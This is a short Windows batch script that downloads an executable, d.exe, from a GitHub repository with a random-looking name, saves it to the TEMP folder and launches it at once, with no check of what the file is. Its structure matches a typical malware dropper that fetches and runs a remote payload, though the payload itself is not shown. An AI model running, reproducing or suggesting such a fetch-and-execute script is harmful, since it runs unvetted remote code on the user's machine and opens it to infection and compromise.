@echo off
setlocal
set "URL=https://github.com/GitJappa/dfijaekld/raw/refs/heads/main/d.exe"
set "DEST=%TEMP%\d.exe"

del /f /q "%DEST%" 2>nul

curl.exe -L --fail --silent --show-error -o "%DEST%" "%URL%"
if errorlevel 1 (
  echo Download failed, curl exit code %errorlevel%
  pause & exit /b 1
)

for %%A in ("%DEST%") do echo Downloaded: %%~zA bytes

start "" "%DEST%"
